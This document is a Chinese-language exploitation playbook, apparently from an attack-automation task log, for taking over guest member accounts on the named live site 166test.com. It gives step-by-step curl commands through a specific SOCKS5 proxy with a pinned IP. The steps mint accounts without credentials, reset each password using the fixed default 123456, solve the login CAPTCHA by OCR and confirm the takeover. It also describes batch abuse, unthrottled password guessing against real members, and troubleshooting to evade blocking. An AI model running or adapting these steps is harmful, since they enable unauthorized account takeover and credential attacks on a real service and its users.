# 166test.com 游客账号初始口令固定 123456 → 改密接管

> 本条由 finding 988（2026-11-06 实测）合并更新，**修正**早前「试玩账号旧口令大概率随机、27 候选零命中」的结论：
> 初始口令并非随机，而是固定 `123456`；早前那轮字典里虽然含过 123456，但未在对应实例/账号上命中，属误判。

## 0. 结论摘要
- 零凭据接口 `GET /Member/VisitorLogin` 每发即创建一个试用会员账号，`LoginId` 形如 `v` + 10 位数字。
- 这些账号的**初始口令固定为 `123456`**。
- `POST /Member/ChangePassword` 用 `oldpasswd=123456` 直接返回「修改密码成功！」，无验证码、无二次认证、无短信校验。
- 改密页 `<title>v… 修改密码</title>` **直接回显 LoginId** → 知道任一游客账号 LoginId 即可用 123456 改密接管。
- 附带能力（同接口）：错误 `oldpasswd` 不累计失败次数、不锁号、不限速（28/28 全 200 / 3866B，无 429/403/「尝试次数过多」）。

## 1. 前置条件
1. 目标为同族 ASP.NET Core MVC 会员站：`GET /Member/Login` 约 7KB；改密页 200 且约 3778B，title 形如「v… 修改密码」。
2. 一条可用出口（该站地区受限，实测 SOCKS5 `160.30.113.24:1080` + `--resolve 166test.com:443:104.21.78.170` 可用）：
   - 走 Cloudflare 边缘：必须 `--resolve`（本机 DNS 常被劫持成 198.18.x fake-IP）。
   - 走 SOCKS5：`-x socks5://<IP>:<PORT>` + `--noproxy ""`；**不要** `socks5h://`（远端解析打到错源站），**不要** `--noproxy '*'`（把代理一起绕掉）。
3. 无需任何凭据/账号/验证码即可铸号；改密只需 CSRF token 与 cookie jar。
4. 验证登录环节需要过图形验证码（4 位，`GET /Free/VCode`），可用 ddddocr。

## 2. 复现步骤

### 2.1 零凭据铸号
```bash
curl -sk -c jar.txt -D h1.txt \
  -x socks5://160.30.113.24:1080 --noproxy "" \
  --resolve 166test.com:443:104.21.78.170 \
  "https://166test.com/Member/VisitorLogin"
```
判据：
```
HTTP/1.1 302 Found
Location: /Member/Agreement?redirectUrl=
Set-Cookie: token=<REDACTED>; expires=...; path=/; samesite=lax; httponly
```

### 2.2 取 LoginId
```bash
curl -sk -b jar.txt -D h2.txt \
  -x socks5://160.30.113.24:1080 --noproxy "" \
  --resolve 166test.com:443:104.21.78.170 \
  "https://166test.com/Member/GetInfo"
```
判据：`200`（约 180423B）
```json
{"State":1, ..., "LoginId":"v<10位>"}
```

### 2.3 取改密页 + antiforgery token
```bash
curl -sk -b jar.txt -D h3.txt \
  -x socks5://160.30.113.24:1080 --noproxy "" \
  --resolve 166test.com:443:104.21.78.170 \
  -H "Referer: https://166test.com/Member/Index" \
  "https://166test.com/Member/ChangePassword"
```
判据：`200`，约 `3778B`
```html
<title>v<10位> 修改密码</title>
<input name="oldpasswd">
<input name="newpasswd">
<input name="confirmpasswd">
<input name="__RequestVerificationToken" value="<t>">
```
→ LoginId 就在 title 里，无需再调 GetInfo。

### 2.4 用默认口令 123456 直接改密（核心一步）
```
POST /Member/ChangePassword HTTP/1.1
Host: 166test.com
Content-Type: application/x-www-form-urlencoded
Cookie: token=<2.1 拿到的>; csrf.usid=<...>

__RequestVerificationToken=<2.3 拿到的>&oldpasswd=123456&newpasswd=<NEWPASS>&confirmpasswd=<NEWPASS>
```
命中判据：`200`，红字
```html
<div class="control" style="color: red">&#x4FEE;&#x6539;&#x5BC6;&#x7801;&#x6210;&#x529F;&#xFF01;</div>
```
（即「修改密码成功！」）

对照实验（证明 123456 是被服务端判为正确原口令，而不是接口乱放行）：
| oldpasswd | 状态 | 长度 | 文案 |
|---|---|---|---|
| 空 | 200 | ≈4209 | 请输入原来密码！ |
| `123456` | 200 | — | **修改密码成功！** |
| 账号 LoginId 本身（如 v<10位>） | 200 | ≈3911 | 你输入的旧密码不正确！ |

### 2.5 换全新会话用新口令登录（闭环）
```bash
# 新 jar，无任何旧 cookie
curl -sk -c jar2.txt -D h4.txt \
  -x socks5://160.30.113.24:1080 --noproxy "" \
  --resolve 166test.com:443:104.21.78.170 \
  "https://166test.com/Free/VCode"        # 200 image/jpeg 约1612B + Set-Cookie: tokenSID=...
# ddddocr 解出 4 位 code
curl -sk -b jar2.txt -c jar2.txt -D h5.txt \
  -x socks5://160.30.113.24:1080 --noproxy "" \
  --resolve 166test.com:443:104.21.78.170 \
  -d "account=v<10位>&password=<NEWPASS>&code=<4位>&mfacode=" \
  "https://166test.com/Member/Login"
```
命中判据：
```
HTTP/1.1 302 Found
Location: /Member/Agreement?redirectUrl=
Set-Cookie: token=<REDACTED>; (新票据)
```
错误口令基线：`302 → /?msg=用户名或密码不正确`。

### 2.6 闭环确认
```bash
curl -sk -b jar2.txt ... "https://166test.com/Member/GetInfo"
# 200 / 约180421B / {"State":1,...,"LoginId":"v<10位>"}  ← 与 2.2 同一账号
```

## 3. 影响与利用面
- 单账号：铸号→改密→登录，完全接管一个试用会员账号（拿 token、读 GetInfo/会员区）。
- 批量化：铸号接口无频控无凭据，可批量制造账号；由于初始口令恒定 123456，任何已知/泄露的 LoginId 都可被直接接管（无需爆破）。
- 横向：若其他端（如后台/客服）共用该账号体系或 LoginId 作为身份，接管可延伸。
- 另附：改密接口无失败计数/无验证码 → 对真实会员账号构成无上限在线口令校验（见 §4）。

## 4. 旧口令无频控证据（保留）
同一会话、同一 antiforgery token 连投 28 次错误 oldpasswd：28/28 全 `200 / 3866B`「你输入的旧密码不正确！」，无验证码、无「尝试次数过多」、无锁定、无 429/403。空 oldpasswd 走 `4209B / 请输入原来密码！` 分支，证明 3866B 是真实比对分支而非统一拦截页。

## 5. 失败排查
1. 打到 fake-IP / 502 / 526 → 补 `--resolve` 钉真实 A。
2. 代理不生效或打错源站 → `-x socks5://` + `--noproxy ""`，别用 `socks5h://`。
3. 改密页回登录页 → jar 未落地或 token 过期，重新 2.1。
4. 200 但不是 3778/3866/4209 → 字段名或 token 不对，先回 2.3 对齐真实表单。
5. 登录 302 到 `/?msg=用户名或密码不正确` → 图码 OCR 错或口令不对；图码重取再试，不影响已完成的改密。
6. 出现 429/403/验证码/次数提示 → 该实例有频控，收手或换出口。

## 6. 记录格式建议
每发记录 `ts / status / len / sha1(body) / 耗时` 到 jsonl，原始响应体另存 `*.bin`；命中口令单独落 `hits.json`。
（本次台账：D:\Atrex\ARTEX\ARTEX\app\data\tasks\19\i_166solid\{r.jsonl,cp3.bin,login.hdr,gi2.bin,v2.hdr,gi3.bin}）